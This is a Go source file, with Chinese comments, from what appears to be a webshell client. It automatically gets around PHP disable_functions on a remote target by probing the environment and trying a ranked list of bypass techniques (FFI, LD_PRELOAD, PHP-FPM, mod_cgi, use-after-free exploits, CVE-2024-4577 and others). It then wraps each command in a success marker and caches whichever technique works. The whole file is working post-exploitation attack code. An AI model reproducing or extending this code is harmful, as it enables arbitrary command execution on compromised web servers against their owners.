package engine

import (
	"context"
	"errors"
	"fmt"
	"log/slog"
	"strings"
	"time"

	"aspartame/internal/engine/bypass"
	"aspartame/internal/engine/shell"
	"aspartame/internal/model"
)

// PHPAutoBypassMarker 是自动绕过手法验证时使用的探针命令输出。
// 只有真正执行了命令的手法才能把它原样带回，避免把「静默失败」误判为成功。
const PHPAutoBypassMarker = "ASPARTAME_PHP_BYPASS_OK"

// bypassMarkerCmd 把真实命令包一层成功标记：shell 先 echo 标记再执行命令。
// 标记出现即证明该手法真的拿到了 shell 且命令已执行——
//   - 空输出命令（touch/cd）不再与「静默失败」混淆；
//   - 命令自身输出含 "Fatal error" 等字样也不会被误判为手法失败而重跑一遍；
//   - 探针与真命令合成一个包，成功手法总请求数减半。
//
// `&&` 在 /bin/sh 与 cmd.exe 下都是连接符；命令原样跟在后面，
// 管道/条件/重定向等语法语义不变（echo 恒成功，不改变 && 右侧的进入条件）。
func bypassMarkerCmd(cmd string) string {
	if strings.TrimSpace(cmd) == "" {
		return "echo " + PHPAutoBypassMarker
	}
	return "echo " + PHPAutoBypassMarker + " && " + cmd
}

// stripBypassMarker 从绕过执行输出里去掉我们加的标记行（只去第一处）。
func stripBypassMarker(s string) string {
	if i := strings.Index(s, PHPAutoBypassMarker+"\r\n"); i >= 0 {
		return s[:i] + s[i+len(PHPAutoBypassMarker)+2:]
	}
	if i := strings.Index(s, PHPAutoBypassMarker+"\n"); i >= 0 {
		return s[:i] + s[i+len(PHPAutoBypassMarker)+1:]
	}
	return strings.Replace(s, PHPAutoBypassMarker, "", 1)
}

// bypassMarkerOK 判断一次标记执行是否成功（手法可用且命令已跑）。
func bypassMarkerOK(resp *shell.Response) bool {
	return resp != nil && resp.OK && strings.Contains(resp.Body, PHPAutoBypassMarker)
}

func stripRespBypassMarker(resp *shell.Response) {
	if resp == nil {
		return
	}
	resp.Body = strings.TrimSpace(stripBypassMarker(resp.Body))
	resp.RawBody = stripBypassMarker(resp.RawBody)
}

// ErrPHPBypassRequired 表示目标禁用了命令执行函数，且当前执行链路要求先由
// 用户确认是否允许自动绕过。终端收到后应弹确认框，确认后带 allowBypass 重试。
var ErrPHPBypassRequired = errors.New("目标禁用了命令执行函数，需要用户确认后再执行自动绕过")

// bypassNeedsConsent 判断当前 ctx 是否明确禁止自动绕过（终端未确认时）。
func bypassNeedsConsent(ctx context.Context) bool {
	allowed, set := shell.BypassConsent(ctx)
	return set && !allowed
}

// phpBypassUse 是某张卡片最近一次成功执行实际使用的绕过方式。
// Method 为空表示没有走绕过（直接执行）；Auto 表示是终端自动探测出来的手法。
type phpBypassUse struct {
	Method string
	Auto   bool
}

// phpBypassOrder 是自动绕过时的优先顺序：
//   - 直接执行类排最前，但参与原语门控：探活确认全部被禁时（none）不会进入候选，
//     不会白跑请求；若是探活信息过期/只禁用了单个函数，直接执行能立刻成功；
//   - FFI / dl / modcgi / FPM / LD_PRELOAD 这类不依赖被禁函数的「硬」手法其次；
//   - eval 类手法最后兜底（它们内部仍调用 system，只有 system 可用才有意义）。
var phpBypassOrder = []string{
	"m_proc_open",
	"m_shell_exec",
	"m_system",
	"m_exec",
	"m_passthru",
	"m_popen",
	"m_ffi",
	"m_dl",
	"m_modcgi",
	"m_fpm",
	"m_fpm_ext",
	"m_ldpreload",
	"m_shock",
	"m_pcntl",
	"m_expect",
	"m_imap",
	"m_gcuaf",
	"m_jsonuaf",
	"m_btuaf",
	"m_filteruaf",
	"m_concat",
	"m_iconv",
	"m_iconv1",
	"m_iconv2",
	"m_com",
	"m_cve20244577",
	"m_imagick",
	"m_preg_e",
	"m_preg_cb",
	"m_assert",
	"m_cufa",
	"m_usort",
	"m_eval",
}

// execPHPAutoBypass 处理「PHP 探活显示全部命令执行函数被 disable_functions 禁用」的场景。
//
// 旧逻辑是在外侧直接拦截并返回错误，用户必须手动去「绕过Disable」页签重新探测/执行；
// 现在改为自动完成：探测环境 → 按可用原语挑选手法 → 标记命令验证手法确实能执行
// （探针与真命令合成一个包，见 bypassMarkerCmd）。验证通过的手法按卡片缓存，
// 后续命令不再重复探测。
func (e *Engine) execPHPAutoBypass(
	ctx context.Context,
	card *model.Card,
	cmd string,
	timeout time.Duration,
) *shell.Response {
	if timeout <= 0 {
		timeout = 15 * time.Second
	}
	// 自动绕过最多尝试多种手法，给整条链路一个总时限，避免目标卡死时拖住终端。
	if _, ok := ctx.Deadline(); !ok {
		var cancel context.CancelFunc
		ctx, cancel = context.WithTimeout(ctx, 45*time.Second)
		defer cancel()
	}
	key := phpBypassKey(card)
	files := bypass.ParseFiles(card.BypassFiles)

	// 先用上次验证成功的手法；目标环境变化（升级/改配置）时自动失效并重新探测。
	// 仍带成功标记：标记缺失才说明手法失效（空输出命令不再误判失效而重跑探测）。
	if method := e.cachedPHPBypass(key); method != "" {
		cachedFiles := files
		if method == "m_fpm" {
			cachedFiles = []string{card.Password}
		}
		resp := e.disp.Execute(ctx, card, bypass.BuildPayloadWith(method, bypassMarkerCmd(cmd), cachedFiles, card.BypassTrigger), timeout)
		if bypassMarkerOK(resp) {
			stripRespBypassMarker(resp)
			e.recordPHPBypassUse(card, method, true)
			return resp
		}
		e.forgetPHPBypass(key, method)
	}

	probe := e.disp.Execute(ctx, card, bypass.ProbePHP, timeout)
	if probe == nil || !probe.OK || !strings.Contains(probe.Body, "===DISABLED===") {
		return shell.Failure(errors.New(
			"目标 PHP 已禁用全部命令执行函数（disable_functions）；自动绕过探测失败。" +
				"请打开顶部「绕过Disable」页签：先点「探测环境」，再点「批量测试」，选择带 ✓ 的手法；或改用文件管理"))
	}
	fields := bypass.ParseMarkers(probe.Body)
	working := bypass.WorkingPrimitives(fields)
	hasPrimitive := make(map[string]bool, len(working))
	for _, p := range working {
		hasPrimitive[p] = true
	}

	candidates := bypassCandidates(hasPrimitive, fields)
	tried := 0
	for _, method := range candidates {
		if ctx.Err() != nil {
			break
		}
		methodFiles := files
		if method.ID == "m_modcgi" && len(methodFiles) == 0 {
			name := bypass.ModCgiScriptName(card.Name + "\x00" + card.URL)
			methodFiles = []string{name, bypass.ModCgiScriptURL(card.URL, name)}
		}
		if method.ID == "m_fpm" {
			// 固定以当前卡片密码为准，兼容旧卡片里残留的源壳密码。
			methodFiles = []string{card.Password}
		}
		// 需要共享库的手法在自动路径里无法上传 .so，跳过；交给「绕过Disable」页签批量测试。
		if (bypass.MethodNeedsSO(method.ID) || bypass.MethodNeedsExtensionSO(method.ID)) && len(methodFiles) == 0 {
			continue
		}
		// 标记与真命令合成一个包：标记回来即证明手法可用且命令已执行，
		// 直接剥掉标记行返回（旧的「探针 + 真命令」两包试法已省去）。
		check := e.disp.Execute(ctx, card, bypass.BuildPayloadWith(method.ID, bypassMarkerCmd(cmd), methodFiles, card.BypassTrigger), timeout)
		if !bypassMarkerOK(check) {
			continue
		}
		tried++
		e.rememberPHPBypass(key, method.ID)
		stripRespBypassMarker(check)
		e.recordPHPBypassUse(card, method.ID, true)
		slog.Info("engine: PHP disable_functions 自动绕过成功",
			"card", card.Name, "method", method.ID, "disabled", fields["DISABLED"])
		return check
	}

	msg := "目标 PHP 已禁用全部命令执行函数（disable_functions"
	if disabled := strings.TrimSpace(fields["DISABLED"]); disabled != "" {
		msg += "：" + disabled
	}
	msg += "）；"
	if tried == 0 {
		msg += "未找到可自动执行的手法（LD_PRELOAD 等手法需要在「绕过Disable」页签批量测试时准备 .so）"
	} else {
		msg += fmt.Sprintf("自动尝试 %d 种绕过手法均未成功", tried)
	}
	msg += "。请打开顶部「绕过Disable」页签：先点「探测环境」，再点「批量测试」，选择带 ✓ 的手法；或改用文件管理"
	return shell.Failure(errors.New(msg))
}

// bypassCandidates 按优先级返回「原语 + 环境都满足」的绕过后选手法。
func bypassCandidates(hasPrimitive map[string]bool, fields map[string]string) []bypass.Method {
	out := make([]bypass.Method, 0, len(phpBypassOrder))
	seen := make(map[string]bool, len(phpBypassOrder))
	add := func(m *bypass.Method) {
		if m == nil || m.ProbeOnly || seen[m.ID] {
			return
		}
		if !bypass.MethodAvailable(*m, hasPrimitive) {
			return
		}
		if bypass.MethodEnvReason(*m, fields) != "" {
			return
		}
		seen[m.ID] = true
		out = append(out, *m)
	}
	for _, id := range phpBypassOrder {
		add(bypass.MethodByID(id))
	}
	// 兜底：环境里探测到的其它手法（m_backtick 与 shell_exec 重复，跳过）。
	for _, m := range bypass.ResolveCandidates(keysOf(hasPrimitive)) {
		if m.Category == "direct" {
			continue
		}
		add(&m)
	}
	return out
}

func keysOf(m map[string]bool) []string {
	out := make([]string, 0, len(m))
	for k := range m {
		out = append(out, k)
	}
	return out
}

// phpResponseIndicatesDisabled 判断一次 PHP 命令执行结果是否是「执行函数被禁用」。
// 真实目标上可能表现为 disable_functions 提示、Warning: xxx() has been disabled，
// 或直接 Fatal error: Call to undefined function system()。
func phpResponseIndicatesDisabled(resp *shell.Response) bool {
	if resp == nil {
		return false
	}
	text := resp.Body + "\n" + resp.RawBody
	if resp.Err != nil {
		text += "\n" + resp.Err.Error()
	}
	lower := strings.ToLower(text)
	if strings.Contains(lower, "has been disabled") || strings.Contains(lower, "disabled for security reasons") {
		return true
	}
	if !strings.Contains(lower, "call to undefined function") && !strings.Contains(lower, "fatal error") {
		return false
	}
	for _, fn := range []string{"system", "shell_exec", "exec", "passthru", "popen", "proc_open", "pcntl_exec"} {
		if strings.Contains(lower, "call to undefined function "+fn) {
			return true
		}
	}
	return false
}

// LooksLikeBypassFailure 暴露给 API 层：固定绕过手法验证时不能把
// NO_FN / NO_FPM / Fatal error 之类响应误判为成功。
func LooksLikeBypassFailure(s string) bool { return looksLikeBypassFailure(s) }

// looksLikeBypassFailure 识别 PHP 侧「手法不可用」的典型回显。
func looksLikeBypassFailure(body string) bool {
	s := strings.TrimSpace(body)
	if s == "" {
		return false // 合法命令可能没有输出（touch/cd 等），不能当失败
	}
	for _, bad := range []string{
		"NO_FN", "NO_FFI", "NO_DL", "NO_DL_UNSUPPORTED", "NO_MEM", "NO_SO", "NO_TEMP", "NO_TRIGGER", "NO_PUTENV", "NO_CGI", "NO_FPM", "NO_FILE", "UNKNOWN_METHOD",
		"NO_GCUAF_FN", "NO_GCUAF_VER", "NO_GCUAF_ARCH", "ASPARTAME_GCUAF_FAIL",
		"NO_JSONUAF_FN", "NO_JSONUAF_VER", "NO_JSONUAF_ARCH", "ASPARTAME_JSONUAF_FAIL",
		"NO_BTUAF_FN", "NO_BTUAF_VER", "NO_BTUAF_ARCH", "ASPARTAME_BTUAF_FAIL",
		"NO_FILTERUAF_FN", "NO_FILTERUAF_VER", "NO_FILTERUAF_ARCH",
		"NO_CONCAT_FN", "NO_CONCAT_VER", "NO_CONCAT_ARCH", "ASPARTAME_CONCAT_FAIL",
		"NO_PCNTL", "NO_IMAP", "NO_IMAP_RSH",
		"NO_SHOCK", "NO_ICONV", "NO_ICONV_TRIGGER", "NO_COM", "NO_IMAGICK",
		"NO_FPMEXT", "NO_FPMEXT_EXT", "NO_CVE4577", "NO_EXPECT", "NO_EXT",
		"Call to undefined function", "has been disabled for security reasons", "FFI API is restricted",
		"Unable to load dynamic library", "Fatal error", "Parse error", "syntax error",
	} {
		if strings.Contains(s, bad) {
			return true
		}
	}
	return false
}

func phpBypassKey(card *model.Card) string {
	if card == nil {
		return ""
	}
	return strings.TrimSpace(card.Name) + "\x00" + strings.TrimSpace(card.URL)
}

// CachedPHPAutoBypass 返回该卡片最近一次自动绕过成功的手法（进程内存缓存）。
// 供「绕过Disable」面板展示，让用户知道终端刚才实际用了什么手法。
func (e *Engine) CachedPHPAutoBypass(card *model.Card) string {
	return e.cachedPHPBypass(phpBypassKey(card))
}

func (e *Engine) cachedPHPBypass(key string) string {
	if key == "" {
		return ""
	}
	e.phpBypassMu.Lock()
	defer e.phpBypassMu.Unlock()
	return e.phpBypass[key]
}

func (e *Engine) rememberPHPBypass(key, method string) {
	if key == "" || method == "" {
		return
	}
	e.phpBypassMu.Lock()
	defer e.phpBypassMu.Unlock()
	if e.phpBypass == nil {
		e.phpBypass = map[string]string{}
	}
	e.phpBypass[key] = method
}

func (e *Engine) forgetPHPBypass(key, method string) {
	if key == "" {
		return
	}
	e.phpBypassMu.Lock()
	defer e.phpBypassMu.Unlock()
	if e.phpBypass[key] == method {
		delete(e.phpBypass, key)
	}
}

// recordPHPBypassUse 记录卡片最近一次成功执行实际使用的绕过手法。
// method 为空表示直接执行成功（用于清掉终端/列表上过期的“正在绕过”标记）。
func (e *Engine) recordPHPBypassUse(card *model.Card, method string, auto bool) {
	key := phpBypassKey(card)
	if key == "" {
		return
	}
	e.phpUseMu.Lock()
	defer e.phpUseMu.Unlock()
	if e.phpUse == nil {
		e.phpUse = map[string]phpBypassUse{}
	}
	e.phpUse[key] = phpBypassUse{Method: method, Auto: auto}
}

// LastPHPBypass 返回卡片最近一次成功执行实际使用的绕过手法。
// ok=false 表示还没有成功执行过；method 为空表示成功执行但没有绕过（直接执行）。
func (e *Engine) LastPHPBypass(card *model.Card) (method string, auto bool, ok bool) {
	key := phpBypassKey(card)
	if key == "" {
		return "", false, false
	}
	e.phpUseMu.Lock()
	defer e.phpUseMu.Unlock()
	v, ok := e.phpUse[key]
	return v.Method, v.Auto, ok
}
